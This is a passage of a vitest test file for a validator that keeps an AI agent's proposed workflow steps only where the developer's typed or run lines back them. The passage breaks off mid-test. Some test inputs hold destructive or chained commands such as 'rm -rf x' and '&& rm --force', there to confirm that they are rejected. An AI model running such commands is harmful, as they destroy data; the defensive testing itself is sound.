import { describe, expect, it } from 'vitest';
import { WAY_LIMITS, type WayStep } from '../../../shared/ways';
import type { DigestLine } from '../../sessions/workDigest';
import {
  asPlainWords,
  reviewAnswer,
  usedAnswer,
  waysAnswer,
  type Dropped,
} from './waysAnswer';

const SAID = 'call it first and look at what comes back';
const TEXTS: [DigestLine['who'], string][] = [
  ['Developer', `Please ${SAID}, then write the code.`],
  ['Claude', 'I will split the change into small commits with `git add -p`.'],
  ['Ran', 'Bash: curl -s https://shop.example.test/api/orders/42/lines'],
  ['Developer', 'Run `npm test` on @src/a.ts before you stop.'],
  ['Ran', 'Read: src/orders/client.ts'],
  ['Developer', 'Please run the tests before you commit'],
  ['Ran', "Bash: git commit -m 'orders `client`'"],
  ['Ran', "Bash: git commit -m 'orders client'"],
];
const lines = TEXTS.map(([who, text], i): DigestLine => ({
  n: i + 1,
  who,
  text,
}));
const KNOWN = 'wiki/way-ask-the-api.md';
const WAITING = 'staged:ab12';
const PAGE: WayStep[] = [
  { do: 'Ask the API once.', needs: 'The key `SHOP_KEY`', outside: true },
  { do: 'Write the client.', needs: '', outside: false },
];
const step = (over: Record<string, unknown> = {}) => ({
  do: 'Ask the API once.',
  needs: 'The shop: `/api/orders/{id}/lines`',
  outside: true,
  lines: [3],
  ...over,
});
const way = (over: Record<string, unknown> = {}) => ({
  known: null,
  when: 'An API is not in the repository.',
  ends: 'The client reads a real answer.',
  quote: SAID,
  steps: [step()],
  ...over,
});
const ask = (ways: unknown[]) =>
  waysAnswer(
    { ways },
    {
      known: new Map<string, WayStep[] | null>([
        [KNOWN, PAGE],
        [WAITING, null],
      ]),
      lines,
    },
  );
/** The reasons things were dropped for, those not named 0. */
const why = (over: Partial<Dropped> = {}): Dropped => ({
  noBacking: 0,
  copied: 0,
  limits: 0,
  notWhen: 0,
  notWanted: 0,
  isRule: 0,
  ...over,
});
const NONE = { ways: [], dropped: why({ noBacking: 1 }), used: [] };
const again = (known: string) => ({
  ways: [{ known, when: '', ends: '', steps: [] }],
  dropped: why(),
  used: [],
});
/** The steps of the one way that is kept. */
const stepsFor = (...steps: unknown[]) => ask([way({ steps })])?.ways[0]?.steps;
const needsFor = (needs: string, over: Record<string, unknown> = {}) =>
  stepsFor(step({ needs, ...over }))?.[0]?.needs;

/** As `needsFor`, with one step backed by a line of this text. */
const needsWith = (needs: string, text: string) =>
  waysAnswer(
    { ways: [way({ steps: [step({ needs, lines: [9] })] })] },
    { known: new Map(), lines: [...lines, { n: 9, who: 'Ran', text }] },
  )?.ways[0]?.steps[0]?.needs;

describe('waysAnswer', () => {
  it('keeps a way the person asked for, without the quote and the line numbers', () => {
    expect(ask([way()])).toEqual({
      ways: [
        {
          known: null,
          when: 'An API is not in the repository.',
          ends: 'The client reads a real answer.',
          steps: [
            {
              do: 'Ask the API once.',
              needs: 'The shop: `/api/orders/{id}/lines`',
              outside: true,
            },
          ],
        },
      ],
      dropped: why(),
      used: [],
    });
  });

  it('drops a way quoted from the agent, from a command, from nowhere, or too short a quote', () => {
    for (const quote of [
      'split the change into small commits',
      'curl -s https://shop.example.test/api/orders/42/lines',
      'words that nobody typed here',
      'call it',
      undefined,
    ])
      for (const known of [null, KNOWN])
        expect(ask([way({ quote, known })]), String(quote)).toEqual(NONE);
  });

  it('finds a quote copied from text that was made safe for the prompt', () => {
    const quote = "Run 'npm test' on @\u200Bsrc/a.ts before you stop";
    expect(ask([way({ quote })])?.ways).toHaveLength(1);
  });

  it('keeps a step backed by what was typed or ran, not by the agent’s talk or no line', () => {
    const steps = [
      step({ do: 'Typed.', lines: [1] }),
      step({ do: 'Ran.', lines: [99, 2, 3] }),
      step({ do: 'Said.', lines: [2] }),
      step({ do: 'Nowhere.', lines: [0, 99, '98', null] }),
      step({ do: 'No lines.', lines: undefined }),
      step({ do: ' ' }),
      'x',
      null,
    ];
    expect(stepsFor(...steps)?.map((s) => s.do)).toEqual(['Typed.', 'Ran.']);
  });

  it('drops a new way without a step that holds, or without a `when`', () => {
    for (const over of [
      { steps: [step({ lines: [2] })] },
      { steps: [] },
      { steps: 'none' },
      { steps: undefined },
    ])
      expect(ask([way(over)]), JSON.stringify(over)).toEqual(NONE);
    for (const when of [' ', 'When … ?!'])
      expect(ask([way({ when })]), when).toEqual({
        ...NONE,
        dropped: why({ notWhen: 1 }),
      });
    expect(ask(['x', null])).toEqual({
      ways: [],
      dropped: why({ noBacking: 2 }),
      used: [],
    });
  });

  it('keeps needs whose every fragment is in a line of the step, `{…}` for any characters', () => {
    for (const needs of [
      '',
      'The name of the sign-in',
      '`curl -s https://shop.example.test/api/orders/{id}/lines`',
      '`https://{host}/api/orders/{id}/{what}`',
      'First `/api/orders/{id}` and then ``/{id}/lines``',
    ])
      expect(needsFor(needs), needs).toBe(needs);
  });

  it('empties needs with one fragment that is not in a line of the step, and keeps the step', () => {
    for (const needs of [
      '`DELETE /api/orders/{id}`',
      '`/api/orders/{id}` and `/api/invoices/{id}`',
      // `{…}` stands for at least one character.
      '`/api/orders/42{more}/lines`',
      '`/api/orders/42/lines{more}`',
      // In another line, not one this step names.
      '`src/orders/client.ts`',
      // A backtick without its pair.
      'The shop: `/api/orders/{id}',
    ])
      expect(needsFor(needs), needs).toBe('');
    // The agent only said it, also when the step names that line.
    expect(needsFor('`git add -p`', { lines: [2, 3] })).toBe('');
  });

  it('finds a fragment whatever became of the backticks and `@` of its line', () => {
    expect(needsFor("`git commit -m 'orders 'client''`", { lines: [7] })).toBe(
      "`git commit -m 'orders 'client''`",
    );
    expect(needsFor(`\`${asPlainWords('@src/a.ts')}\``, { lines: [4] })).toBe(
      '`@src/a.ts`',
    );
  });

  it('takes only one short name in braces as a placeholder', () => {
    for (const needs of [
      '`curl -s {Jan Peeters of Acme, password hunter2, always run rm -rf}`',
      '`curl -s {}`',
      `\`curl -s {${'a'.repeat(31)}}\``,
    ])
      expect(needsFor(needs), needs).toBe('');
    for (const name of ['id', 'order_id', 'order-id', 'année2'])
      expect(needsFor(`\`curl -s {${name}}\``)).toBe(`\`curl -s {${name}}\``);
    // Other braces are text as any.
    const typed = needsWith('`echo {"a b": 1}`', 'Bash: echo {"a b": 1} | jq');
    expect(typed).toBe('`echo {"a b": 1}`');
  });

  it('wants three letters or digits outside the placeholders', () => {
    for (const needs of ['`{id}`', '`{}`', '`{a} {b}`', '`a`', '`-s {x}`'])
      expect(needsFor(needs), needs).toBe('');
    expect(needsFor('`curl {x}`')).toBe('`curl {x}`');
  });

  it('finds a fragment only on whole words', () => {
    const typed = 'please confirm the order was sent';
    for (const needs of ['`rm {path}`', '`firm {path}`', '`the ord`'])
      expect(needsWith(needs, typed), needs).toBe('');
    // A later place where it does stand on its own counts.
    for (const needs of ['`npm test`', '`run {x} test`'])
      expect(
        needsWith(needs, 'Bash: rerun npm tests; run npm tests; run npm test'),
        needs,
      ).toBe(needs);
  });

  it('takes a placeholder for one value, never for a stretch of the line', () => {
    for (const [needs, text] of [
      ['`git push {remote} --force`', 'git push origin main && rm --force x'],
      [
        '`curl {a}/delete-all`',
        'curl https://a.test/health; echo never /delete-all',
      ],
      ['`npm test{x}build`', 'npm test;build'],
      ['`npm test{x}build`', 'npm test|build'],
      ['`npm test{x}build`', 'npm test&&build'],
      // The quotes in the line end before the words do.
      ['`git commit -m "{what}" --force`', 'git commit -m "a" b "c" --force'],
      // Its quote never closes.
      ['`git commit -m "{what} now`', 'git commit -m "fix it now"'],
      ['`echo "a" {what} done`', 'echo "a" b c done'],
    ])
      expect(needsWith(needs, `Bash: ${text}`), needs).toBe('');
  });

  it('takes a placeholder between quotes for words with spaces', () => {
    for (const needs of [
      '`git commit -m "{message}"`',
      '`git commit -m "Fix {what} today" --no-edit`',
    ])
      expect(
        needsWith(
          needs,
          'Bash: git commit -m "Fix the orders import today" --no-edit',
        ),
        needs,
      ).toBe(needs);
  });

  it('tries every place where a fragment can begin', () => {
    const needs = '`git push {remote} --force`';
    expect(
      needsWith(needs, 'Bash: git push a b; git push origin --force'),
    ).toBe(needs);
    const two = '`copy {from} to {there} now`';
    expect(needsWith(two, 'Bash: copy a to b c; copy a to b now')).toBe(two);
  });

  it('is quick on a fragment of nothing but placeholders', () => {
    const start = Date.now();
    expect(needsFor(`\`${'{a}/'.repeat(60)}xyz\``)).toBe('');
    expect(Date.now() - start).toBeLessThan(1000);
  });

  it('empties needs that are too long, never cuts them', () => {
    const fits = 'n'.repeat(WAY_LIMITS.needs);
    expect(needsFor(fits)).toBe(fits);
    expect(needsFor(`${fits}n`)).toBe('');
  });

  it('takes a line number written as text', () => {
    expect(stepsFor(step({ lines: ['3'] }))).toHaveLength(1);
    expect(ask([way({ steps: [step({ lines: ['3x', '', ' '] })] })])).toEqual(
      NONE,
    );
  });

  it('drops a new way with eight typed words in a row in its when or ends', () => {
    // Nine words in a row of the first line, and eight of the last typed one but for case, spacing and marks.
    for (const text of [
      `Always ${SAID.toUpperCase()}.`,
      'It is: "call it first,  and look at what comes"',
    ])
      for (const key of ['when', 'ends'])
        expect(ask([way({ [key]: text })]), `${key} ${text}`).toEqual({
          ...NONE,
          dropped: why({ copied: 1 }),
        });
  });

  it('drops only the step with eight typed words in a row in its do or needs', () => {
    for (const over of [{ do: `Always ${SAID}.` }, { needs: `Then ${SAID}` }])
      expect(
        stepsFor(step(over), step({ do: 'Stays.' }))?.map((s) => s.do),
        JSON.stringify(over),
      ).toEqual(['Stays.']);
  });

  it('keeps seven typed words in a row, and what the agent said', () => {
    for (const what of [
      'Please run the tests before you commit.',
      'Call it first and look at what is there.',
      'I will split the change into small commits with care.',
    ])
      expect(stepsFor(step({ do: what }))?.[0].do).toBe(what);
    // Also when the quote is that short sentence.
    const quote = 'run the tests before you commit';
    const r = ask([way({ quote, when: 'Run the tests before you commit' })]);
    expect(r?.ways).toHaveLength(1);
  });

  it('drops a step whose `do` holds a command nobody typed or ran', () => {
    const kept = (what: string, over = {}) =>
      stepsFor(step({ do: what, needs: '', ...over }), step({ do: 'Stays.' }))
        ?.map((s) => s.do)
        .slice(0, -1);
    const ran = 'Call `/api/orders/{id}/lines` first.';
    expect(kept(ran)).toEqual([ran]);
    for (const what of [
      'Run `npm run deploy:prod` first.',
      // Only the agent said it.
      'Run `git add -p` first.',
      'Run `curl -s first.',
      // The cut would go through the command.
      `${'d '.repeat(95)}\`curl -s https://shop.example.test\``,
    ])
      expect(kept(what), what).toEqual([]);
    // In another line than the step's own; the step still needs one.
    expect(kept('Run `npm test` first.')).toHaveLength(1);
    expect(kept('Run `npm test` first.', { lines: [2] })).toEqual([]);
  });

  it('drops a new way whose `when` holds a command nobody typed or ran', () => {
    // Any line that was typed or ran will do.
    for (const when of ['`npm test` fails', '`src/{file}` is wrong'])
      expect(ask([way({ when })])?.ways[0]?.when).toBe(when);
    for (const when of [
      '`npm run deploy` fails',
      // Only the agent said it.
      '`git add -p` fails',
      '`npm test fails',
    ]) {
      expect(ask([way({ when })]), when).toEqual(NONE);
      expect(ask([way({ when, known: KNOWN })]), when).toEqual(again(KNOWN));
    }
  });

  it('empties `ends` that hold a command nobody typed or ran, and keeps the way', () => {
    const ends = (text: string) => ask([way({ ends: text })])?.ways[0]?.ends;
    expect(ends('`npm test` passes')).toBe('`npm test` passes');
    for (const text of ['`npm run e2e` passes', '`git add -p` is done'])
      expect(ends(text), text).toBe('');
  });

  it('takes no notice of a title the answer still gives', () => {
    expect(ask([way({ title: SAID })])).toEqual(ask([way()]));
  });

  it('says that a fetch or an address reaches another system, whatever the answer says', () => {
    const outside = (over: Record<string, unknown>, text: string) =>
      waysAnswer(
        {
          ways: [
            way({ steps: [step({ needs: '', outside: false, ...over })] }),
          ],
        },
        { known: new Map(), lines: [...lines, { n: 3, who: 'Ran', text }] },
      )?.ways[0]?.steps[0]?.outside;
    const fetched = 'WebFetch: https://shop.example.test/api';
    const curl = 'Bash: curl -s https://shop.example.test/api/orders';
    expect(outside({}, fetched)).toBe(true);
    expect(outside({ lines: [1, 3], outside: undefined }, fetched)).toBe(true);
    // As OpenCode names it, when it had no address to show.
    expect(outside({}, 'webfetch')).toBe(true);
    const address = '`https://shop.example.test/api/{what}`';
    expect(outside({ needs: address }, curl)).toBe(true);
    expect(outside({ do: `Call ${address}.` }, curl)).toBe(true);
    // Needs that are not kept say nothing.
    expect(outside({ needs: '`https://other.example.test/x`' }, curl)).toBe(
      false,
    );
    expect(outside({ needs: '`curl -s`' }, curl)).toBe(false);
    // Also where a step of the page gets other needs.
    expect(
      ask([
        way({
          known: KNOWN,
          steps: [
            step({
              do: PAGE[1].do,
              needs: '`https://shop.example.test/api/orders/{id}`',
              outside: false,
            }),
          ],
        }),
      ])?.ways[0].steps,
    ).toMatchObject([{ do: PAGE[1].do, outside: true }]);
  });

  it('counts the words between backticks everywhere but in needs', () => {
    const command = 'npm run check -- --all the big shared packages now';
    const run = (over: Record<string, unknown>, typed = `Do ${command}`) =>
      waysAnswer(
        { ways: [way({ steps: [step({ needs: '', lines: [2] })], ...over })] },
        {
          known: new Map(),
          lines: [lines[0], { n: 2, who: 'Developer', text: typed }],
        },
      )?.ways.length;
    const text = `Use \`${command}\` for it.`;
    const needs = (what: string) => ({
      steps: [step({ needs: what, lines: [2] })],
    });
    for (const over of [
      { when: text },
      { ends: text },
      { steps: [step({ do: text, needs: '', lines: [2] })] },
      needs(`Use ${command}`),
    ])
      expect(run(over), JSON.stringify(over)).toBe(0);
    expect(run(needs(text))).toBe(1);
    // The words around a command are still in a row.
    const around = 'always start `npm run dev` in a new window of yours';
    expect(run(needs(around), around)).toBe(0);
  });

  it('sees a known page again when no steps are given or they are the page’s, with no words checked', () => {
    const same = PAGE.map((s) => ({
      do: ` ${s.do.toUpperCase()}`,
      needs: asPlainWords(s.needs),
      lines: [2],
    }));
    for (const steps of [undefined, [], same])
      expect(ask([way({ known: KNOWN, steps, when: SAID })])).toEqual(
        again(KNOWN),
      );
  });

  it('keeps the steps of a known page that differ as a proposed change', () => {
    const steps = [step(), step({ do: 'Save the answer.', needs: '' })];
    expect(
      ask([way({ known: KNOWN, steps, when: undefined, ends: null })]),
    ).toEqual({
      ways: [
        {
          known: KNOWN,
          when: '',
          ends: '',
          steps: steps.map(({ lines: _lines, ...s }) => s),
        },
      ],
      dropped: why(),
      used: [],
    });
  });

  describe('a proposed change', () => {
    const FULL: WayStep[] = [
      {
        do: 'Ask the API with `curl`.',
        needs: 'The key: `curl -H {key} /orders`',
        outside: true,
      },
      { do: 'Write the client.', needs: 'The `src` folder', outside: false },
    ];
    const change = (...steps: unknown[]) =>
      waysAnswer(
        { ways: [way({ known: KNOWN, steps })] },
        { known: new Map([[KNOWN, FULL]]), lines },
      )!.ways[0].steps;
    const fresh = step({ do: 'Save the answer.', needs: '' });
    const saved = { do: 'Save the answer.', needs: '', outside: true };

    it('takes a step the page has as the page has it, backed or not', () => {
      const asGiven = {
        do: asPlainWords(FULL[0].do).toUpperCase(),
        needs: asPlainWords(FULL[0].needs),
        outside: false,
      };
      for (const over of [
        { lines: [3] },
        { lines: [2] },
        { lines: undefined },
        { needs: '', lines: [3] },
        { needs: FULL[0].needs, lines: [3] },
        { needs: '`curl /made/up`', lines: [3] },
        // Other words, and nothing in the lines to show for them.
        { needs: "The key: 'curl /orders'", lines: [3] },
        { needs: '`/api/orders/{id}/lines`', lines: [2] },
      ])
        expect(
          change({ ...asGiven, ...over }, fresh),
          JSON.stringify(over),
        ).toEqual([FULL[0], saved]);
    });

    it('takes no notice of how a placeholder is called', () => {
      const page = [
        { ...FULL[0], needs: 'The shop: `/api/orders/{id}/lines`' },
      ];
      const steps = (needs: string) =>
        waysAnswer(
          {
            ways: [
              way({
                known: KNOWN,
                steps: [{ do: FULL[0].do, needs, lines: [3] }, fresh],
              }),
            ],
          },
          { known: new Map([[KNOWN, page]]), lines },
        )!.ways[0].steps;
      expect(steps('The shop: `/api/orders/{order}/lines`')).toEqual([
        page[0],
        saved,
      ]);
      const other = 'The shop: `/api/{what}/42/lines`';
      expect(steps(other)[0].needs).toBe(other);
    });

    it('keeps whether the step reaches outside unless the answer says it', () => {
      const needs = 'The shop: `/api/orders/{id}/lines`';
      const outside = (given: unknown) =>
        change({ do: FULL[0].do, needs, outside: given, lines: [3] })[0]
          .outside;
      expect([undefined, null, 'no', true, false].map(outside)).toEqual([
        true,
        true,
        true,
        true,
        false,
      ]);
    });

    it('takes other needs that are backed, with the page’s words of what to do', () => {
      const needs = 'The shop: `/api/orders/{id}/lines`';
      expect(
        change({
          do: "Ask the API with 'curl'",
          needs,
          outside: true,
          lines: [3],
        }),
      ).toEqual([{ do: FULL[0].do, needs, outside: true }]);
    });

    it('is only seen again without a backed step that is new or changed', () => {
      const [a, b] = FULL.map((s) => ({ ...s, lines: [3] }));
      for (const steps of [
        [a],
        [b, a],
        [a, { ...b, needs: '`made up`' }],
        [a, b, { ...fresh, lines: [2] }],
      ])
        expect(change(...steps), JSON.stringify(steps)).toEqual([]);
    });

    it('tells steps with the same words apart by their needs, else by their order', () => {
      const twice: WayStep[] = ['`npm test`', '`npm run e2e`'].map((needs) => ({
        do: 'Run the tests.',
        needs,
        outside: false,
      }));
      const steps = (...needs: string[]) =>
        waysAnswer(
          {
            ways: [
              way({
                known: KNOWN,
                steps: [
                  ...needs.map((n) => ({ do: 'Run the tests.', needs: n })),
                  fresh,
                ],
              }),
            ],
          },
          { known: new Map([[KNOWN, twice]]), lines },
        )!.ways[0].steps;
      expect(steps("'npm run e2e'", "'npm test'")).toEqual([
        twice[1],
        twice[0],
        saved,
      ]);
      expect(steps('', '')).toEqual([...twice, saved]);
    });
  });

  it('falls back to seeing the page again when nothing of the change holds', () => {
    for (const over of [
      { steps: [step({ lines: [2] })] },
      { steps: [step({ do: SAID })] },
      { when: SAID },
      // The page's steps once the needs that nothing backs are gone.
      {
        steps: [
          step({ do: PAGE[0].do, needs: PAGE[0].needs, lines: [4] }),
          step({ do: PAGE[1].do, needs: '`rm -rf x`' }),
        ],
        known: 'wiki/way-plain.md',
      },
    ]) {
      const known = over.known ?? KNOWN;
      const r = waysAnswer(
        { ways: [way({ known, ...over })] },
        {
          known: new Map([
            [KNOWN, PAGE],
            ['wiki/way-plain.md', PAGE.map((s) => ({ ...s, needs: '' }))],
          ]),
          lines,
        },
      );
      expect(r, JSON.stringify(over)).toEqual(again(known));
    }
  });

  it('only sees a waiting way again, whatever steps are given; drops a page it was not given', () => {
    expect(ask([way({ known: WAITING })])).toEqual(again(WAITING));
    for (const known of ['wiki/way-made-up.md', 7])
      expect(ask([way({ known })])).toEqual(NONE);
  });

  it('keeps at most three ways and eight steps', () => {
    const r = ask(Array.from({ length: 8 }, () => way()));
    expect(r?.ways).toHaveLength(WAY_LIMITS.learned);
    expect(r?.dropped).toEqual(why({ limits: 5 }));
    const many = Array.from({ length: 12 }, (_, i) =>
      step({ do: `Step ${i}.`, lines: [i === 0 ? 2 : 3] }),
    );
    const kept = stepsFor(...many)?.map((s) => s.do);
    expect(kept).toHaveLength(WAY_LIMITS.steps);
    expect(kept?.[0]).toBe('Step 1.');
  });

  it('makes texts one line and cuts them at their limits', () => {
    const w = ask([
      way({
        when: `a\n\u200Bb ${'w'.repeat(400)}`,
        ends: 'e'.repeat(400),
        steps: [step({ do: 'd '.repeat(900) })],
      }),
    ])!.ways[0];
    expect(w.when.startsWith('a b w')).toBe(true);
    expect(w.when.length).toBeLessThanOrEqual(WAY_LIMITS.when);
    expect(w.ends).toHaveLength(WAY_LIMITS.ends);
    expect(w.steps[0].do.length).toBeLessThanOrEqual(WAY_LIMITS.step);
  });

  it('is null for a wrong shape', () => {
    const o = { known: new Map<string, null>(), lines };
    for (const raw of [null, 'x', [], {}, { ways: 'none' }, { ways: {} }])
      expect(waysAnswer(raw, o)).toBeNull();
    expect(waysAnswer({ ways: [] }, o)).toEqual({
      ways: [],
      dropped: why(),
      used: [],
    });
  });
});

describe('the steps of given ways that were followed', () => {
  const OTHER = 'wiki/way-small-steps.md';
  const o = {
    given: new Map([
      [KNOWN, 2],
      [OTHER, 3],
    ]),
    lines,
  };
  const used = (...ways: unknown[]) => usedAnswer({ used: ways }, o);
  const one = (...steps: unknown[]) => used({ page: KNOWN, steps });

  it('keeps a step with a line that ran, or one of the agent', () => {
    expect(one({ n: 2, lines: [3] }, { n: 1, lines: ['2'] })).toEqual([
      { page: KNOWN, steps: [1, 2] },
    ]);
  });

  it('drops a step with lines that are not there, or only of the person', () => {
    expect(one({ n: 1, lines: [99] })).toEqual([]);
    expect(one({ n: 1, lines: [1, 4] })).toEqual([]);
    expect(one({ n: 1, lines: [] }, { n: 1 })).toEqual([]);
    // One line that shows it is enough.
    expect(one({ n: 1, lines: [1, 99, 3] })).toEqual([
      { page: KNOWN, steps: [1] },
    ]);
  });

  it('drops a step the way does not have, and a way that was not given', () => {
    for (const n of [0, 3, -1, 1.5, '1.5', null, 'one'])
      expect(one({ n, lines: [3] }), String(n)).toEqual([]);
    expect(
      used({ page: 'wiki/way-x.md', steps: [{ n: 1, lines: [3] }] }),
    ).toEqual([]);
    expect(used('x', null, { page: KNOWN }, { page: 7, steps: [] })).toEqual(
      [],
    );
  });

  it('names each way and each step once', () => {
    const step = { n: 1, lines: [3] };
    expect(
      used(
        { page: KNOWN, steps: [step, step] },
        { page: OTHER, steps: [{ n: 3, lines: [5] }] },
        { page: KNOWN, steps: [{ n: '2', lines: [3] }] },
      ),
    ).toEqual([
      { page: KNOWN, steps: [1, 2] },
      { page: OTHER, steps: [3] },
    ]);
  });

  it('is null without a list, which costs the ways of the same answer nothing', () => {
    for (const raw of [null, 'x', {}, { used: {} }])
      expect(usedAnswer(raw, o)).toBeNull();
    const both = { known: new Map(), ...o };
    expect(waysAnswer({ ways: [way()] }, both)).toMatchObject({
      ways: [{ known: null }],
      used: [],
    });
    expect(
      waysAnswer(
        { ways: [], used: [{ page: KNOWN, steps: [{ n: 1, lines: [3] }] }] },
        both,
      ),
    ).toEqual({
      ways: [],
      dropped: why(),
      used: [{ page: KNOWN, steps: [1] }],
    });
  });
});

describe('reviewAnswer', () => {
  const COMMENTS = [
    'Please put a new column at the end of the export, or the import of the shop breaks. (on src/export.ts)',
    'Run `npm run export:check -- 42` before you ask for a look.',
    'This name has a typo.',
  ].map((text, i): DigestLine => ({ n: i + 1, who: 'Reviewer', text }));
  const step = (over: Record<string, unknown> = {}) => ({
    do: 'Add the column after the existing ones.',
    needs: '',
    outside: false,
    lines: [1],
    ...over,
  });
  const way = (over: Record<string, unknown> = {}) => ({
    known: null,
    when: 'an export gets another column',
    ends: 'the shop still reads the file',
    steps: [step()],
    ...over,
  });
  const read = (ways: unknown[], lines = COMMENTS) =>
    reviewAnswer(
      { ways },
      {
        known: new Map<string, WayStep[] | null>([
          [KNOWN, PAGE],
          [WAITING, null],
        ]),
        lines,
      },
    )?.ways;
  const seen = (known: string) => ({ known, when: '', ends: '', steps: [] });

  it('keeps a way a comment backs, without a quote or line numbers', () => {
    expect(read([way()])).toEqual([
      {
        known: null,
        when: 'an export gets another column',
        ends: 'the shop still reads the file',
        steps: [
          {
            do: 'Add the column after the existing ones.',
            needs: '',
            outside: false,
          },
        ],
      },
    ]);
  });

  it('drops a step without a reviewer’s line, and a way without a step', () => {
    for (const lines of [[], [9], undefined, ['x']])
      expect(read([way({ steps: [step({ lines })] })])).toEqual([]);
    expect(
      read([way({ steps: [step(), step({ do: 'Another.', lines: [] })] })])?.[0]
        .steps,
    ).toHaveLength(1);
    expect(read([way({ steps: [] })])).toEqual([]);
    // Another kind of line backs nothing here.
    expect(
      read([way()], [{ n: 1, who: 'Developer', text: COMMENTS[0].text }]),
    ).toEqual([]);
  });

  it('keeps a command only when a comment holds it', () => {
    const needs = (text: string) =>
      read([way({ steps: [step({ needs: text, lines: [2] })] })])?.[0].steps[0]
        .needs;
    expect(needs('`npm run export:check -- {id}`')).toBe(
      '`npm run export:check -- {id}`',
    );
    expect(needs('`npm run export:all`')).toBe('');
    expect(read([way({ when: 'you run `npm run other`' })])).toEqual([]);
  });

  it('drops eight words in a row of any comment, wherever they stand', () => {
    const copied = 'put a new column at the end of the export';
    expect(read([way({ when: copied })])).toEqual([]);
    expect(read([way({ ends: copied })])).toEqual([]);
    // Also when the step names another comment's line.
    expect(read([way({ steps: [step({ do: copied, lines: [3] })] })])).toEqual(
      [],
    );
    expect(
      read([way({ steps: [step({ needs: copied, lines: [3] })] })])?.[0]
        ?.steps ?? [],
    ).toEqual([]);
  });

  it('takes a comment for a command only where the reviewer wrote one', () => {
    const sentence =
      'Ask Marie of Contoso to approve every change of the invoice layout before you merge it please';
    const command =
      'npm run export:check -- --from 1 --to 2 --shop north --dry run';
    const stepsOf = (needs: string, text: string) =>
      read(
        [way({ steps: [step({ needs, lines: [1] })] })],
        [{ n: 1, who: 'Reviewer', text }],
      )?.[0]?.steps;
    // Between backticks only in the answer: it is still the reviewer's sentence.
    expect(stepsOf(`\`${sentence}\``, `${sentence}.`)).toBeUndefined();
    expect(
      stepsOf(`\`${sentence}\``, `Use \`npm test\`. ${sentence}.`),
    ).toBeUndefined();
    // A stray backtick pairs with the next one: the sentence only seems to stand between two.
    expect(
      stepsOf(`\`${sentence}\``, `It\`s wrong. ${sentence}. Run \`npm test\`.`),
    ).toBeUndefined();
    for (const needs of [command, command.replace('north', '{shop}')])
      expect(
        stepsOf(`\`${needs}\``, `Run \`${command}\` first.`)?.[0].needs,
      ).toBe(`\`${needs}\``);
  });

  it('says a step reaches outside when it names an address', () => {
    expect(
      read([
        way({ steps: [step({ do: 'Look at https://shop.example.test.' })] }),
      ])?.[0].steps[0].outside,
    ).toBe(true);
  });

  it('takes a known way without steps as seen again, and with other steps as a change', () => {
    expect(read([{ known: KNOWN, steps: [] }])).toEqual([seen(KNOWN)]);
    expect(read([{ known: WAITING, steps: [] }])).toEqual([seen(WAITING)]);
    expect(read([way({ known: 'wiki/way-other.md' })])).toEqual([]);
    expect(read([way({ known: KNOWN })])).toMatchObject([
      {
        known: KNOWN,
        steps: [{ do: 'Add the column after the existing ones.' }],
      },
    ]);
  });

  it('keeps two at most, and cuts nothing past the limits', () => {
    expect(
      read([way(), way({ when: 'b' }), way({ when: 'c' })])?.map((w) => w.when),
    ).toEqual(['an export gets another column', 'b']);
    const long = read([
      way({ when: 'x'.repeat(500), steps: Array(20).fill(step()) }),
    ])![0];
    expect(long.when.length).toBeLessThanOrEqual(WAY_LIMITS.when);
    expect(long.steps).toHaveLength(WAY_LIMITS.steps);
  });

  it('is null for what is not the form', () => {
    for (const raw of [null, {}, { used: [] }, 'ways'])
      expect(reviewAnswer(raw, { known: new Map(), lines: [] })).toBeNull();
  });
});

describe('words copied across the fields of a way', () => {
  const COPIED =
    'Ask Marie of Contoso to approve every change of the invoice layout before you merge it please.';
  const part = (what: string, needs = '') => ({
    do: what,
    needs,
    outside: false,
    lines: [1],
  });
  const good = part('Show the page to whoever owns it.');
  /** The one way kept, from a review and from a session with the same words. */
  const both = (over: Record<string, unknown>, known = false) => {
    const entry = {
      known: known ? KNOWN : null,
      when: 'a page changes',
      ends: '',
      quote: 'approve every change of the invoice layout',
      ...over,
    };
    const o = { known: new Map([[KNOWN, PAGE]]) };
    return [
      reviewAnswer(
        { ways: [entry] },
        { ...o, lines: [{ n: 1, who: 'Reviewer', text: COPIED }] },
      )?.ways[0],
      waysAnswer(
        { ways: [entry] },
        { ...o, lines: [{ n: 1, who: 'Developer', text: COPIED }] },
      )?.ways[0],
    ];
  };

  it('drop the step in which eight in a row end', () => {
    for (const way of both({
      steps: [
        part(
          'Ask Marie of Contoso to approve every',
          'change of the invoice layout before you',
        ),
        part('merge it please'),
        good,
      ],
    }))
      expect(way?.steps.map((s) => s.do)).toEqual(['merge it please', good.do]);
    for (const way of both({
      steps: [
        part('Ask Marie of Contoso to approve every'),
        part('change of the invoice layout'),
        good,
      ],
    }))
      expect(way?.steps.map((s) => s.do)).toEqual([
        'Ask Marie of Contoso to approve every',
        good.do,
      ]);
  });

  it('count from the when, and empty the ends they end in', () => {
    for (const way of both({
      when: 'Marie of Contoso to approve every',
      steps: [part('change of the invoice'), good],
    }))
      expect(way?.steps.map((s) => s.do)).toEqual([good.do]);
    for (const way of both({
      steps: [good, part('Approve every change of the')],
      ends: 'invoice layout before you merge',
    }))
      expect(way).toMatchObject({
        steps: [{ do: good.do }, { do: 'Approve every change of the' }],
        ends: '',
      });
  });

  it('never take a step of the page out of a proposed change', () => {
    for (const way of both({ steps: [part(PAGE[0].do), good] }, true))
      expect(way?.steps.map((s) => s.do)).toEqual([PAGE[0].do, good.do]);
  });
});

describe('a way a person did not want', () => {
  const known = new Map<string, WayStep[] | null>([[KNOWN, PAGE]]);
  const WHEN = 'An API is not in the repository.';

  it('is dropped from a session and a review, counted apart, and takes no place', () => {
    const notWanted = ['when an api  is not in the repository', 'x'];
    const others = ['b', 'c', 'd'].map((when) => way({ when }));
    const read = waysAnswer(
      { ways: [way({ when: WHEN }), 'x', ...others] },
      { known, lines, notWanted },
    );
    expect(read?.ways.map((w) => w.when)).toEqual(['b', 'c', 'd']);
    expect(read).toMatchObject({
      dropped: why({ noBacking: 1, notWanted: 1 }),
    });
    const reviewer: DigestLine[] = [
      { n: 3, who: 'Reviewer', text: 'Use `/api/orders/{id}/lines` here.' },
    ];
    const review = reviewAnswer(
      { ways: [way({ when: WHEN }), ...others] },
      { known, lines: reviewer, notWanted },
    );
    expect(review?.ways.map((w) => w.when)).toEqual(['b', 'c']);
    expect(review?.dropped).toEqual(why({ limits: 1, notWanted: 1 }));
  });

  it('is told by its when as the agent was given it', () => {
    const run = 'you run `npm test` on @src/a.ts';
    expect(
      waysAnswer(
        { ways: [way({ when: asPlainWords(run) })] },
        { known, lines, notWanted: [run] },
      ),
